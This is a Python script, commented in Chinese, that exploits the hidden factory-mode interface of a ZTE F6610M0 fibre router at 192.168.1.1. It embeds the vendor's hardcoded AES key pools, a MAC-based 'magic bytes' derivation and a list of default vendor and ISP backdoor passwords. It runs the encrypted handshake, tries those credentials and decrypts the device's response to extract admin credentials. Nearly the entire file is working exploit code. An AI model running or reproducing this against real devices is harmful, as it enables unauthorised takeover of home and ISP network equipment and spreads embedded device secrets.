# -*- coding: utf-8 -*-
"""中兴 webFac 工厂模式独立移植 — F6610M0 @ 192.168.1.1:8080"""
import re, sys, urllib.request, urllib.error
sys.stdout.reconfigure(encoding="utf-8", errors="replace")
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

IP = "192.168.1.1"
PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 80
BASE = "http://%s:%d" % (IP, PORT)

AES_KEY_POOL = bytes([
    0x7B,0x56,0xB0,0xF7,0xDA,0x0E,0x68,0x52,0xC8,0x19,0xF3,0x2B,0x84,0x90,0x79,0xE5,
    0x62,0xF8,0xEA,0xD2,0x64,0x93,0x87,0xDF,0x73,0xD7,0xFB,0xCC,0xAA,0xFE,0x75,0x43,
    0x1C,0x29,0xDF,0x4C,0x52,0x2C,0x6E,0x7B,0x45,0x3D,0x1F,0xF1,0xDE,0xBC,0x27,0x85,
    0x8A,0x45,0x91,0xBE,0x38,0x13,0xDE,0x67,0x32,0x08,0x54,0x11,0x75,0xF4,0xD3,0xB4,
    0xA4,0xB3,0x12,0x86,0x67,0x23,0x99,0x4C,0x61,0x7F,0xB1,0xD2,0x30,0xDF,0x47,0xF1,
    0x76,0x93,0xA3,0x8C,0x95,0xD3,0x59,0xBF,0x87,0x8E,0xF3,0xB3,0xE4,0x76,0x49,0x88])
AES_KEY_POOL_NEW = bytes([
    0x8C,0x23,0x65,0xD1,0xFC,0x32,0x45,0x37,0x11,0x28,0x71,0x63,0x07,0x20,0x69,0x14,
    0x73,0xE7,0xD4,0x53,0x13,0x24,0x36,0xC2,0xB5,0xE1,0xFC,0xCF,0x8A,0x9A,0x41,0x89,
    0x3C,0x49,0xCF,0x5C,0x72,0x8C,0x9E,0xEB,0x75,0x0D,0x3F,0xD1,0xFE,0xCC,0x57,0x65,
    0x7A,0x35,0x21,0x3E,0x68,0x53,0x7E,0x97,0x02,0x48,0x74,0x71,0x95,0x34,0x53,0x84,
    0xB4,0xC3,0xE2,0xD6,0x27,0x3D,0xE6,0x5D,0x72,0x9C,0xBC,0x3D,0x03,0xFD,0x76,0xC1,
    0x9C,0x25,0xA8,0x92,0x47,0xE4,0x18,0x0F,0x24,0x3F,0x4F,0x67,0xEC,0x97,0xF4,0x99])
AES_KEY_POOL_RERAND = bytes([
    0x9C,0x33,0x75,0xD1,0x1C,0x42,0x45,0x37,0x18,0x48,0x91,0x73,0x17,0x45,0x79,0x44,
    0x43,0xD7,0xD5,0x73,0x33,0x54,0x76,0xD2,0xC5,0xF1,0x2C,0x4F,0x7A,0xBA,0x61,0xD9,
    0x5C,0x69,0xDF,0x8C,0xD2,0x1C,0xDE,0x3B,0x35,0x2D,0x2F,0xE1,0xDE,0x4C,0x77,0xF5,
    0x1A,0x65,0xD1,0xFE,0x18,0x43,0x8E,0xA7,0x42,0x08,0x04,0x78,0xD5,0xE4,0xF3,0x34,
    0xA4,0xD3,0xF2,0x36,0x47,0x6D,0x86,0x9D,0x42,0x65,0x13,0x42,0xDC,0x42,0x99,0x48,
    0xDC,0x67,0x9F,0x9E,0xDC,0x46,0x37,0x5F,0x84,0x9F,0x6F,0x76,0xCE,0x79,0x4F,0x49])
MOD, EXP = 0x9E9, 0x4F8 - 1

def _pad(b): return b + b"\x00" * (16 - len(b) % 16)
def ecb_encrypt(data, key):
    return Cipher(algorithms.AES(key), modes.ECB()).encryptor().update(_pad(data))
def ecb_decrypt(data, key):
    if len(data) % 16: data = _pad(data)
    return (Cipher(algorithms.AES(key), modes.ECB()).decryptor().update(data)).rstrip(b"\x00")
def key_pool(version, r, new_r=0):
    idx, pool = r, AES_KEY_POOL
    if version == 2:
        idx = ((0x1000193 * r) & 0x3F ^ new_r) % 60
        pool = AES_KEY_POOL_NEW
    elif version == 3:
        pool = AES_KEY_POOL_RERAND
    return bytes((b ^ 0xA5) & 0xFF for b in pool[idx:idx+24])

def power(w):
    w %= MOD; acc = 1; e = EXP
    while e:
        if e & 1: acc = (acc * w) % MOD
        w = (w * w) % MOD; e >>= 1
    return acc & 0xFF
_REV = {}
for _v in range(MOD): _REV.setdefault(power(_v), _v)
def magic_bytes(mac):
    vals = [_REV[b] for b in mac] + [0]*6
    out = bytearray()
    for v in vals[:11]: out += bytes([v & 0xFF, (v >> 8) & 0xFF, 0, 0])
    out += bytes([vals[11] & 0xFF, (vals[11] >> 8) & 0xFF])
    return bytes(out)

import http.client, time
def post(path, body, raw=False):
    if isinstance(body, str): body = body.encode()
    req = urllib.request.Request(BASE + path, data=body)
    try:
        r = urllib.request.urlopen(req, timeout=8)
        return r.read(), r.status
    except urllib.error.HTTPError as e:
        return e.read(), e.code
    except http.client.RemoteDisconnected:
        return b"", 200
    except (ConnectionError, OSError) as e:
        return b"", -1

key = b""; version = 0

def post_entry(plain):
    return post("/webFacEntry", ecb_encrypt(plain, key))

# [0] reset
body, st = post("/webFac", "SendSq.gch")
print("[0] SendSq reset ->", st, body[:80])
# [1] factory mode
body, st = post("/webFac", "RequestFactoryMode.gch")
print("[1] RequestFactoryMode ->", st, body[:80])
time.sleep(2)
# [2] handshake
body, st = post("/webFac", "SendSq.gch?rand=0\r\n")
print("[2] SendSq rand=0 ->", st, body[:120])
text = body.decode("utf-8", "replace")
if "re_rand=" in text:
    version = 3
    key = key_pool(3, int(re.search(r"re_rand=(\d+)", text).group(1)))
    print("    v3 re_rand, key derived")
elif "newrand" in text:
    version = 2
    new_r = int(re.sub(r"[^0-9]", "", text.replace("newrand=", "")) or 0)
    key = key_pool(2, 0, new_r)
    print("    v2 newrand, key derived")
elif body == b"":
    version = 1
    key = key_pool(1, 0, 0)
    print("    v1 empty, key derived")
else:
    print("    unknown handshake:", text[:100]); sys.exit(1)

CRED = [
    ("telecomadmin", "nE7jA%5m"),
    ("factorymode", "nE%jA@5b"),
    ("CMCCAdmin", "aDm8H%MdA"),
    ("user", "Zk2523Gb"),
    ("CMCCAdmin", "Zk2523Gb"),
    ("root", "Zte521"),
]

import time as _t

MACS = [bytes.fromhex("001122334455"),   # 改成你本机网卡 MAC（设备看到的源 MAC）
        bytes.fromhex("000729553557")]   # 历史公认 MAC

def full_run(mac):
    global key, version
    print("\n########## 客户端 MAC =", mac.hex(":"), "##########")
    body, st = post("/webFac", "SendSq.gch")
    print("[0] reset ->", st)
    body, st = post("/webFac", "RequestFactoryMode.gch")
    print("[1] RequestFactoryMode ->", st)
    _t.sleep(2)
    body, st = post("/webFac", "SendSq.gch?rand=0\r\n")
    text = body.decode("utf-8", "replace")
    print("[2] SendSq ->", st, text[:60])
    if "re_rand=" in text:
        version = 3
        key = key_pool(3, int(re.search(r"re_rand=(\d+)", text).group(1)))
    elif "newrand" in text:
        version = 2
        new_r = int(re.sub(r"[^0-9]", "", text.replace("newrand=", "")) or 0)
        key = key_pool(2, 0, new_r)
    elif body == b"":
        version = 1
        key = key_pool(1, 0, 0)
    else:
        print("    握手异常"); return None
    print("    版本 v%d, key=%s" % (version, key.hex()))
    # SendInfo 带 MAC 魔数
    if version == 1:
        print("[3] v1 免 SendInfo")
    else:
        payload = b"SendInfo.gch?info=6|" if version == 3 else b"SendInfo.gch?info=12|" + magic_bytes(mac)
        body, st = post_entry(payload)
        print("[3] SendInfo(len=%d) -> %d %s" % (len(payload), st, body[:60]))
    sep = "?" if version == 3 else "?&"
    cred_ok = None
    for ver_flag in (50, 61):
        for user, pw in CRED:
            cmd = ("CheckLoginAuth.gch%sversion%d&user=%s&pass=%s" % (sep, ver_flag, user, pw)).encode()
            body, st = post_entry(cmd)
            tag = "OK " if st == 200 else "ERR"
            print("[4] v%d %s %s/%s -> %d" % (ver_flag, tag, user, pw, st))
            if st == 200 and cred_ok is None:
                cred_ok = (ver_flag, user, pw)
        if cred_ok:
            break
    if not cred_ok:
        return None
    for mode in (2, 3, 1, 0):
        _t.sleep(0.5)
        body, st = post_entry(("FactoryMode.gch?mode=%d&user=notused" % mode).encode())
        plain = ecb_decrypt(body, key).decode("utf-8", "replace") if body else ""
        print("[5] mode=%d -> %d len=%d plain=%r" % (mode, st, len(body), plain[:200]))
        if plain:
            return plain
    ms = int(_t.time() * 1000)
    body, st = post_entry(("FactoryMode.gch?time%d&mode=2&user=notused" % ms).encode())
    plain = ecb_decrypt(body, key).decode("utf-8", "replace") if body else ""
    print("[5] time变体 -> %d plain=%r" % (st, plain[:200]))
    return plain or None

result = None
for mac in MACS:
    result = full_run(mac)
    if result:
        break
print("\n最终:", result)

# ── 精确复刻 zteOnu flow.go V2 时序 ──
import time as _t2
def exact_run(mac, user, pw):
    global key, version
    print("\n########## exact v2: mac=%s cred=%s/%s ##########" % (mac.hex(":"), user, pw))
    try:
        post("/", "")
    except Exception:
        pass
    body, st = post("/webFac", "SendSq.gch")
    print("[0] reset ->", st, "(400/200空 均正常)")
    body, st = post("/webFac", "RequestFactoryMode.gch")
    print("[1] reqFactory ->", st)
    r = int(_t2.time()) % 60
    body, st = post("/webFac", "SendSq.gch?rand=%d\r\n" % r)
    text = body.decode("utf-8", "replace")
    print("[2] sendSq rand=%d -> %d %r" % (r, st, text[:60]))
    m = re.search(r"newrand=(\d+)", text)
    if not m:
        print("    非 v2"); return
    version = 2
    key = key_pool(2, r, int(m.group(1)))
    print("    key =", key.hex())
    payload = b"SendInfo.gch?info=12|" + magic_bytes(mac)
    body, st = post_entry(payload)
    print("[3] sendInfo ->", st, body[:40])
    cmd = ("CheckLoginAuth.gch?&version61&user=%s&pass=%s" % (user, pw)).encode()
    body, st = post_entry(cmd)
    print("[4] checkLoginAuth v61 ->", st, body[:40])
    body, st = post_entry(b"FactoryMode.gch?mode=2&user=notused")
    plain = ecb_decrypt(body, key).decode("utf-8", "replace") if body else ""
    print("[5] factoryMode -> %d len=%d plain=%r" % (st, len(body), plain[:200]))
    return plain

for mac in MACS:
    for cred in [("factorymode", "nE%jA@5b"), ("telecomadmin", "nE7jA%5m"), ("CMCCAdmin", "aDm8H%MdA")]:
        out = exact_run(mac, *cred)
        if out and "user=" in out:
            print(">>> 拿到凭据:", out)
            break
